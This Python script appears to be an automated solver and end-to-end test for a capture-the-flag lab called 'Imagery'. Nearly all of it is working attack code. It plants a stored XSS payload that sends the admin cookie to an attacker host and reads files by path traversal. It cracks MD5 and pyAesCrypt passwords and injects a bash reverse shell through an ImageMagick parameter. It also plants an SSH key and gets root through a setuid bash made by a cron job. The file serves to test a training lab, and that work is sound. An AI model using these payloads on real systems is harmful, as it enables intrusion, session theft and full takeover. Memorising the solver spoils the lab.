#!/usr/bin/env python3
"""Independent, non-root player E2E for the complete Imagery attack path."""
from __future__ import annotations

import hashlib
import http.server
import io
import os
import re
import socket
import subprocess
import tempfile
import threading
import time
import urllib.parse
import zipfile
from pathlib import Path

import pexpect
import pyAesCrypt
import requests
from pexpect.fdpexpect import fdspawn

BASE = os.environ.get("TARGET_URL", "http://imagery-target:8000").rstrip("/")
ATTACKER_HOST = "imagery-attacker"
WORDLIST = Path("/attack/wordlist.txt")
EXPECTED_USER = os.environ["EXPECTED_USER_FLAG"]
EXPECTED_ROOT = os.environ["EXPECTED_ROOT_FLAG"]
callback_event = threading.Event()
callback_value = {"cookie": None}


class CallbackHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        parsed = urllib.parse.urlsplit(self.path)
        if parsed.path == "/cookie":
            callback_value["cookie"] = urllib.parse.parse_qs(parsed.query).get("value", [None])[0]
            callback_event.set()
        self.send_response(204)
        self.end_headers()

    def log_message(self, *_):
        pass


def start_callback_server():
    server = http.server.ThreadingHTTPServer(("0.0.0.0", 9090), CallbackHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server


def recover_md5(password_hash: str) -> str:
    for candidate in WORDLIST.read_text(encoding="utf-8").splitlines():
        if hashlib.md5(candidate.encode()).hexdigest() == password_hash:
            return candidate
    raise AssertionError("The known account hash was not recovered from the offline wordlist")


def recover_backup_password(encrypted_path: Path, output_path: Path) -> str:
    for candidate in WORDLIST.read_text(encoding="utf-8").splitlines():
        output_path.unlink(missing_ok=True)
        try:
            pyAesCrypt.decryptFile(str(encrypted_path), str(output_path), candidate, 64 * 1024)
            return candidate
        except Exception:
            continue
    raise AssertionError("The pyAesCrypt archive password was not recovered")


def read_admin_file(session: requests.Session, relative_path: str) -> bytes:
    response = session.get(
        BASE + "/admin/get_system_log",
        params={"log_identifier": relative_path},
        timeout=20,
    )
    response.raise_for_status()
    return response.content


def wait_for_prompt(child, pattern: str, timeout: int = 20):
    child.expect(pattern, timeout=timeout)


def main() -> None:
    if not re.fullmatch(r"TTP\{[a-z2-7]{16}\}", EXPECTED_USER):
        raise SystemExit("User Flag format is invalid")
    if not re.fullmatch(r"TTP\{[a-z2-7]{16}\}", EXPECTED_ROOT):
        raise SystemExit("Root Flag format is invalid")

    landing = requests.get(BASE + "/", timeout=20)
    landing.raise_for_status()
    assert "Image Gallery" in landing.text and "/static/app.js" in landing.text
    assert requests.get(BASE + "/static/app.css", timeout=20).status_code == 200

    callback_server = start_callback_server()
    print("[1/8] Register a normal account and submit a stored bug report")
    player = requests.Session()
    response = player.post(
        BASE + "/register",
        json={"username": "student@imagery.lab", "password": "studentpass"},
        timeout=20,
    )
    response.raise_for_status()
    response = player.post(
        BASE + "/login",
        json={"username": "student@imagery.lab", "password": "studentpass"},
        timeout=20,
    )
    response.raise_for_status()
    payload = (
        '<img src=x onerror="new Image().src=\'http://' + ATTACKER_HOST +
        ':9090/cookie?value=\'+encodeURIComponent(document.cookie)">'
    )
    response = player.post(
        BASE + "/report_bug",
        json={"name": "Gallery rendering issue", "details": payload},
        timeout=20,
    )
    response.raise_for_status()

    print("[2/8] Wait for the real administrator Chromium session to execute the stored XSS")
    if not callback_event.wait(90):
        raise AssertionError("Administrator browser did not execute the submitted report")
    match = re.search(r"(?:^|;\s*)session=([^;]+)", callback_value["cookie"] or "")
    if not match:
        raise AssertionError("The browser callback did not contain the Flask session cookie")
    admin_session = requests.Session()
    admin_session.cookies.set("session", match.group(1))
    response = admin_session.get(BASE + "/admin/bug_reports", timeout=20)
    response.raise_for_status()
    assert response.json()["success"] is True

    print("[3/8] Use the administrative log-download traversal to read source and live JSON data")
    edit_source = read_admin_file(admin_session, "../../../../home/web/web/api_edit.py").decode("utf-8", "replace")
    assert "shell=True" in edit_source and "apply_visual_transform" in edit_source
    database = read_admin_file(admin_session, "../../../../home/web/web/db.json").decode("utf-8", "replace")
    import json
    live_data = json.loads(database)
    testuser = next(user for user in live_data["users"] if user["username"] == "testuser@imagery.lab")
    testuser_password = recover_md5(testuser["password"])
    assert testuser_password == "iambatman"

    print("[4/8] Download the real encrypted backup through the same file-read flaw and recover mark")
    with tempfile.TemporaryDirectory() as temporary:
        encrypted = Path(temporary) / "web_20250806_120723.zip.aes"
        decrypted = Path(temporary) / "backup.zip"
        encrypted.write_bytes(read_admin_file(admin_session, "../../../../var/backup/web_20250806_120723.zip.aes"))
        backup_password = recover_backup_password(encrypted, decrypted)
        assert backup_password == "bestfriends"
        with zipfile.ZipFile(decrypted) as archive:
            backup_data = json.loads(archive.read("db.json"))
        mark = next(user for user in backup_data["users"] if user["username"] == "mark@imagery.lab")
        mark_password = recover_md5(mark["password"])
        assert mark_password == "supersmash"

    print("[5/8] Authenticate as testuser, upload a real image and trigger ImageMagick shell injection")
    response = player.post(
        BASE + "/login",
        json={"username": "testuser@imagery.lab", "password": testuser_password},
        timeout=20,
    )
    response.raise_for_status()
    png = bytes.fromhex(
        "89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c489"
        "0000000b49444154789c636000020000050001a5f645400000000049454e44ae426082"
    )
    response = player.post(
        BASE + "/upload_image",
        files={"image": ("sample.png", png, "image/png")},
        data={"title": "Sample image", "description": "A normal uploaded image", "group": "My Images"},
        timeout=20,
    )
    response.raise_for_status()
    image_id = response.json()["image"]["id"]
    gallery = player.get(BASE + "/images", timeout=20)
    gallery.raise_for_status()
    assert any(image["id"] == image_id for image in gallery.json()["images"])
    original_image = gallery.json()["images"][0]
    image_response = player.get(BASE + original_image["url"], timeout=20)
    image_response.raise_for_status()
    assert image_response.headers.get("Content-Type", "").startswith("image/")

    normal_transform = player.post(
        BASE + "/apply_visual_transform",
        json={"imageId": image_id, "transformType": "crop", "params": {"x": "0", "y": "0", "width": "1", "height": "1"}},
        timeout=20,
    )
    normal_transform.raise_for_status()
    assert normal_transform.json()["success"] is True

    reverse_listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    reverse_listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    reverse_listener.bind(("0.0.0.0", 4444))
    reverse_listener.listen(1)
    reverse_listener.settimeout(60)
    injection = "0; nohup bash -c 'bash -i >& /dev/tcp/" + ATTACKER_HOST + "/4444 0>&1' >/dev/null 2>&1 </dev/null & #"
    response = player.post(
        BASE + "/apply_visual_transform",
        json={
            "imageId": image_id,
            "transformType": "crop",
            "params": {"x": injection, "y": "0", "width": "1", "height": "1"},
        },
        timeout=20,
    )
    response.raise_for_status()
    connection, _ = reverse_listener.accept()
    reverse_listener.close()

    shell = fdspawn(connection.fileno(), encoding="utf-8", timeout=20)
    shell.sendline("python3 -c 'import pty; pty.spawn(\"/bin/bash\")'")
    shell.expect(r"web@[^\r\n]*[$#] ")
    shell.sendline("whoami")
    shell.expect(r"web\s")
    shell.sendline("su - mark")
    shell.expect("Password:")
    shell.sendline(mark_password)
    shell.expect(r"mark@[^\r\n]*[$#] ")
    shell.sendline("cat /home/mark/user.txt")
    shell.expect(re.escape(EXPECTED_USER))
    user_output = shell.before + shell.after
    assert EXPECTED_USER in user_output

    print("[6/8] Recover the mark foothold, read User Flag and establish real SSH key access")
    key_path = Path("/tmp/imagery-e2e-key")
    subprocess.run(
        ["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", str(key_path)],
        check=True,
    )
    public_key = key_path.with_suffix(".pub").read_text(encoding="utf-8").strip()
    shell.sendline(
        "mkdir -p ~/.ssh && chmod 700 ~/.ssh && printf '%s\\n' '" +
        public_key + "' > ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys"
    )
    shell.expect(r"mark@[^\r\n]*[$#] ")
    shell.sendline("exit")
    connection.close()

    print("[7/8] SSH as mark and reset the real Charcol application configuration")
    ssh = pexpect.spawn(
        "ssh",
        [
            "-tt", "-i", str(key_path),
            "-o", "StrictHostKeyChecking=no",
            "-o", "UserKnownHostsFile=/dev/null",
            "mark@imagery-target",
        ],
        encoding="utf-8",
        timeout=25,
    )
    ssh.expect(r"mark@[^\r\n]*[$#] ")
    ssh.sendline("sudo charcol -R")
    ssh.expect("Enter system password for user 'mark' to confirm:")
    ssh.sendline(mark_password)
    ssh.expect("Charcol application password has been reset to default")
    ssh.sendline("sudo charcol shell")
    ssh.expect("press Enter to use 'no password' mode:")
    ssh.sendline("")
    ssh.expect("Are you sure you want to use 'no password' mode?")
    ssh.sendline("yes")
    ssh.expect("Please restart the application for changes to take effect")
    ssh.sendline("sudo charcol shell")
    ssh.expect("charcol>")
    ssh.sendline('auto add --schedule "* * * * *" --command "cp /bin/bash /var/tmp/ttp-bash; chown root:root /var/tmp/ttp-bash; chmod 6777 /var/tmp/ttp-bash" --name "ttp-root"')
    ssh.expect("Enter system password for user 'mark' to confirm:")
    ssh.sendline(mark_password)
    ssh.expect("added successfully")
    ssh.sendline("exit")
    ssh.expect(r"mark@[^\r\n]*[$#] ")

    print("[8/8] Wait for the real root cron job and retrieve the exact Root Flag")
    ssh.sendline("for i in $(seq 1 85); do if [ -u /var/tmp/ttp-bash ]; then break; fi; sleep 1; done; /var/tmp/ttp-bash -p -c 'cat /root/root.txt'")
    ssh.expect(re.escape(EXPECTED_ROOT), timeout=100)
    ssh.sendline("exit")
    ssh.close(force=True)
    callback_server.shutdown()
    print("PASS: stored XSS -> admin cookie -> path traversal -> MD5 and pyAesCrypt recovery -> ImageMagick command injection -> web -> mark/SSH -> Charcol reset -> root cron")
    print("PASS: both retrieved Flags match the immutable release manifest and Challenge answers")


if __name__ == "__main__":
    main()
